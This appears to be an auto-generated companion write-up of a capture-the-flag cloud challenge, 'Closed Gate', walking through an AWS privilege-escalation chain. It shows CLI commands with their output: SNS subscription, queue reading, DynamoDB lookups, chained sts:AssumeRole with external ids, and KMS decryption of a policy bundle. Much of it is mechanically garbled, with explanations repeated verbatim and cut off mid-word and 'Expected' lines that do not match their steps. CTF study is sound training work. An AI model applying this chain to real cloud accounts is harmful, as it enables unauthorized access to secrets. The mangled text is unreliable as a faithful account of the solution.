# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7BBD47D21BC9EB9B`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: cloud/Closed Gate/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/cloud/Closed%20Gate/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

Closed Gate 24th June 2026 Prepared By: kangwijen Challenge Author(s): kangwijen Difficulty: Medium

## Concept

Closed Gate 24th June 2026 Prepared By: kangwijen Challenge Author(s): kangwijen Difficulty: Medium

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- AWS CLI basics
- SNS subscribe and SQS message correlation
- Chained sts:AssumeRole with ExternalId from live artifacts

## Tools

python, file

## Phases

### analysis: Step 1 - Subscribe to the plate unlock topic and read the notify queue

The briefing names registry-plate-notify-queue directly, so a read against it before touching anything else is the obvious first move: No Messages key comes back. An empty queue with no backlog means something has to trigger delivery before there is anything to read, and the clerk policy has no sns:ListSubscriptions permission to check what is already wired up. The two topics found during enumeration are the only candidates, and subscribing the notify queue to registry-plate-sealed-notice fails

```bash
aws sqs receive-message \
  --queue-url "${AWS_ENDPOINT_URL%/}/728491650384/registry-plate-notify-queue" \
  --max-number-of-messages 1 \
  --visibility-timeout 30
```

**Expected:** returned nothing now returns traffic.

### analysis: Step 1 - Subscribe to the plate unlock topic and read the notify queue (command 2)

The briefing names registry-plate-notify-queue directly, so a read against it before touching anything else is the obvious first move: No Messages key comes back. An empty queue with no backlog means something has to trigger delivery before there is anything to read, and the clerk policy has no sns:ListSubscriptions permission to check what is already wired up. The two topics found during enumeration are the only candidates, and subscribing the notify queue to registry-plate-sealed-notice fails

```bash
aws sns subscribe \
  --topic-arn arn:aws:sns:us-east-1:728491650384:registry-plate-sealed-notice \
  --protocol sqs \
  --notification-endpoint arn:aws:sqs:us-east-1:728491650384:registry-plate-notify-queue

An error occurred (AccessDenied) when calling the Subscribe operation: User is not authorized to perform: sns:Subscribe
```

**Expected:** returned nothing now returns traffic.

### analysis: Step 1 - Subscribe to the plate unlock topic and read the notify queue (command 3)

The briefing names registry-plate-notify-queue directly, so a read against it before touching anything else is the obvious first move: No Messages key comes back. An empty queue with no backlog means something has to trigger delivery before there is anything to read, and the clerk policy has no sns:ListSubscriptions permission to check what is already wired up. The two topics found during enumeration are the only candidates, and subscribing the notify queue to registry-plate-sealed-notice fails

```bash
aws sns subscribe \
  --topic-arn arn:aws:sns:us-east-1:728491650384:registry-plate-unlock \
  --protocol sqs \
  --notification-endpoint arn:aws:sqs:us-east-1:728491650384:registry-plate-notify-queue

{
    "SubscriptionArn": "arn:aws:sns:us-east-1:728491650384:registry-plate-unlock:355d26f0-4346-4fca-8390-9bf8d4f34f8a"
}
```

**Expected:** returned nothing now returns traffic.

### analysis: Step 2 - Correlate the maintenance queue against the live plate

The briefing also names registry-maintenance-queue, readable by the same clerk credentials. With a confirmed live plate id in hand, draining this second queue and filtering for anything that references PLATE-4E8C is the natural next move: This body matches the live plate id, but the job_external_id is stale-job-ext-4e8c. The word "stale" is a strong signal that this particular value will not validate against IAM later. Continuing to drain the queue turns up a second row for the same plate with a

```bash
aws sqs receive-message \
  --queue-url "${AWS_ENDPOINT_URL%/}/728491650384/registry-maintenance-queue" \
  --max-number-of-messages 1 \
  --visibility-timeout 30

{
    "Messages": [
        {
            "MessageId": "0d2e555a-7f56-4a93-a7b8-809beb5ee841",
            "ReceiptHandle": "",
            "MD5OfBody": "f5664c809635db74ba7a240162075bc4",
            "Body": "{\"plate_id\": \"PLATE-4E8C\", \"job_external_id\": \"stale-job-ext-4e8c\", \"job\": \"CUSTODY_AUDIT\", \"lane\": \"maintenance\"}"
        }
    ]
}
```

### analysis: Step 2 - Correlate the maintenance queue against the live plate (command 2)

The briefing also names registry-maintenance-queue, readable by the same clerk credentials. With a confirmed live plate id in hand, draining this second queue and filtering for anything that references PLATE-4E8C is the natural next move: This body matches the live plate id, but the job_external_id is stale-job-ext-4e8c. The word "stale" is a strong signal that this particular value will not validate against IAM later. Continuing to drain the queue turns up a second row for the same plate with a

```bash
aws sqs receive-message \
  --queue-url "${AWS_ENDPOINT_URL%/}/728491650384/registry-maintenance-queue" \
  --max-number-of-messages 1 \
  --visibility-timeout 30

{
    "Messages": [
        {
            "MessageId": "41efdfa5-5d1f-43a2-95af-e40252c34635",
            "ReceiptHandle": "",
            "MD5OfBody": "065d08f3a0554a4153a4430e8bf991fa",
            "Body": "{\"plate_id\": \"PLATE-4E8C\", \"job_external_id\": \"registry-job-custody-4e8c\", \"job\": \"CUSTODY_AUDIT\", \"lane\": \"maintenance\"}"
        }
    ]
}
```

### analysis: Step 3 - Load the DynamoDB plate index row

With a plate id and a job external id confirmed, the table named in the briefing, registry-plate-index, is worth a direct GetItem rather than a scan. The clerk policy does not allow listing or scanning the table freely, only reading a specific row by key, which is why the queue correlation had to happen first. One row is worth far more than both queues combined. status: ACTIVE confirms what the notify queue already implied, and the same response lays out every role ARN and external id needed for

```bash
aws dynamodb get-item \
  --table-name registry-plate-index \
  --key '{"plate_id":{"S":"PLATE-4E8C"}}'

{
    "Item": {
        "plate_id": { "S": "PLATE-4E8C" },
        "status": { "S": "ACTIVE" },
        "cfn_stack": { "S": "registry-shard-stack-live" },
        "custody_external_id": { "S": "registry-job-custody-4e8c" },
        "indexer_external_id": { "S": "registry-indexer-relay-4e8c" },
        "verifier_external_id": { "S": "registry-verifier-bind-4e8c" },
        "custodian_external_id": { "S": "registry-custodian-seal-4e8c" },
        "policy_bundle_key": { "S": "bundles/live/registry-policy-bundle-4e8c.enc" },
        "policy_kms_key_id": { "S": "91ecd0f3-62d2-4ec2-91df-ec4c01c4e1dd" },
        "notes": { "S": "Live outer ring custody lane for crown shard verifier." },
        "custody_role_arn": { "S": "arn:aws:iam::728491650384:role/registry-custody-reader" },
        "indexer_role_arn": { "S": "arn:aws:iam::728491650384:role/registry-indexer" },
        "verifier_role_arn": { "S": "arn:aws:iam::728491650384:role/registry-verifier-runner" },
        "custodian_role_arn": { "S": "arn:aws:iam::728491650384:role/shard-custodian" },
        "artifacts_bucket": { "S": "registry-sealed-artifacts" },
        "notify_queue": { "S": "registry-plate-notify-queue" },
        "maintenance_queue": { "S": "registry-maintenance-queue" },
        "sns_topic": { "S": "registry-plate-unlock" }
    }
}
```

### analysis: Step 4 - Read CloudFormation stack outputs

cfn_stack points at registry-shard-stack-live. A CloudFormation stack's outputs are the standard place to expose values meant for other resources to consume, which makes them worth reading next: Two outputs matter here: a Secrets Manager secret name, and a second KMS key id that is different from the policy_kms_key_id already pulled from DynamoDB. Two separate CMKs showing up this early is a hint that whatever decrypts the policy bundle later will not be the same key that decrypts the final secr

```bash
aws cloudformation describe-stacks --stack-name registry-shard-stack-live

{
    "Stacks": [
        {
            "StackId": "arn:aws:cloudformation:us-east-1:728491650384:stack/registry-shard-stack-live/3917374e-6ebd-4c4b-a44a-9709efaa952c",
            "StackName": "registry-shard-stack-live",
            "CreationTime": "2026-07-14T07:00:43.262151+00:00",
            "StackStatus": "CREATE_COMPLETE",
            "Outputs": [
                {
                    "OutputKey": "ShardSecretName",
                    "OutputValue": "registry/shard/live-shard-4e8c"
                },
                {
                    "OutputKey": "ShardKmsKeyId",
                    "OutputValue": "18dc41a7-fb9c-494a-9997-e7de71bf228e"
                }
            ]
        }
    ]
}
```

**Expected:** outputs matter here: a Secrets Manager secret name, and a second KMS key id that is different from the policy_kms_key_id already pulled from DynamoDB.

### analysis: Step 5 - Assume `registry-custody-reader` (hop 1 of 4)

Everything gathered so far, the plate row's custody_role_arn and the maintenance queue's job_external_id, points at a single AssumeRole call: The trust policy on this role checks only the ExternalId, which is why neither the plate id nor the stale maintenance value from step 2 would have worked here. Exporting the returned credentials keeps the next calls scoped to this role instead of the original clerk identity:

```bash
aws sts assume-role \
  --role-arn arn:aws:iam::728491650384:role/registry-custody-reader \
  --role-session-name outer-custody \
  --external-id registry-job-custody-4e8c

{
    "Credentials": {
        "AccessKeyId": "",
        "SecretAccessKey": "",
        "SessionToken": "",
        "Expiration": "2026-07-14T08:03:13+00:00"
    },
    "AssumedRoleUser": {
        "AssumedRoleId": "AROAN8A2LPKXZS0Z1XKM:outer-custody",
        "Arn": "arn:aws:sts::728491650384:assumed-role/registry-custody-reader/outer-custody"
    }
}
```

### analysis: Step 5 - Assume `registry-custody-reader` (hop 1 of 4) (command 2)

Everything gathered so far, the plate row's custody_role_arn and the maintenance queue's job_external_id, points at a single AssumeRole call: The trust policy on this role checks only the ExternalId, which is why neither the plate id nor the stale maintenance value from step 2 would have worked here. Exporting the returned credentials keeps the next calls scoped to this role instead of the original clerk identity:

```bash
export AWS_ACCESS_KEY_ID=
export AWS_SECRET_ACCESS_KEY=
export AWS_SESSION_TOKEN=
```

### exploitation: Step 6 - Download and decrypt the policy bundle

registry-custody-reader turns out to be scoped for one job: reading the sealed artifacts bucket and decrypting with the policy CMK. The bundle key pulled from DynamoDB, bundles/live/registry-policy-bundle-4e8c.enc, downloads without issue: The object is ciphertext, not something usable on its own, so kms:Decrypt against the policy_kms_key_id from the plate row is the next call: This bundle is the actual payload the chain has been building toward: a managed policy ARN, ShardReaderPolicy, and a do

```bash
aws s3 cp \
  s3://registry-sealed-artifacts/bundles/live/registry-policy-bundle-4e8c.enc \
  /tmp/policy-bundle.enc

Completed 1.0 KiB/1.0 KiB
```

### exploitation: Step 6 - Download and decrypt the policy bundle (command 2)

registry-custody-reader turns out to be scoped for one job: reading the sealed artifacts bucket and decrypting with the policy CMK. The bundle key pulled from DynamoDB, bundles/live/registry-policy-bundle-4e8c.enc, downloads without issue: The object is ciphertext, not something usable on its own, so kms:Decrypt against the policy_kms_key_id from the plate row is the next call: This bundle is the actual payload the chain has been building toward: a managed policy ARN, ShardReaderPolicy, and a do

```bash
aws kms decrypt \
  --ciphertext-blob fileb:///tmp/policy-bundle.enc \
  --key-id 91ecd0f3-62d2-4ec2-91df-ec4c01c4e1dd \
  --output text \
  --query Plaintext | base64 -d > /tmp/bundle.json

cat /tmp/bundle.json

{
  "managed_policy_arn": "arn:aws:iam::728491650384:policy/ShardReaderPolicy",
  "policy_document": {
    "Version": "2012-10-17",
    "Statement": [
      {
        "Sid": "CallerIdentity",
        "Effect": "Allow",
        "Action": "sts:GetCallerIdentity",
        "Resource": "*"
      },
      {
        "Sid": "ReadLiveShardSecret",
        "Effect": "Allow",
        "Action": "secretsmanager:GetSecretValue",
        "Resource": "arn:aws:secretsmanager:us-east-1:728491650384:secret:<REDACTED_SECRET>"
      },
      {
        "Sid": "DecryptLiveShard",
        "Effect": "Allow",
        "Action": "kms:Decrypt",
        "Resource": "arn:aws:kms:us-east-1:728491650384:key/18dc41a7-fb9c-494a-9997-e7de71bf228e"
      }
    ]
  }
}
```

### exploitation: Step 6 - Download and decrypt the policy bundle (command 3)

registry-custody-reader turns out to be scoped for one job: reading the sealed artifacts bucket and decrypting with the policy CMK. The bundle key pulled from DynamoDB, bundles/live/registry-policy-bundle-4e8c.enc, downloads without issue: The object is ciphertext, not something usable on its own, so kms:Decrypt against the policy_kms_key_id from the plate row is the next call: This bundle is the actual payload the chain has been building toward: a managed policy ARN, ShardReaderPolicy, and a do

```bash
python3 -c \
  "import json; d=json.load(open('/tmp/bundle.json')); json.dump(d['policy_document'], open('/tmp/shard-reader-policy.json','w'), indent=2)"
```

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `cloud/Closed Gate/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/cloud/Closed%20Gate/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
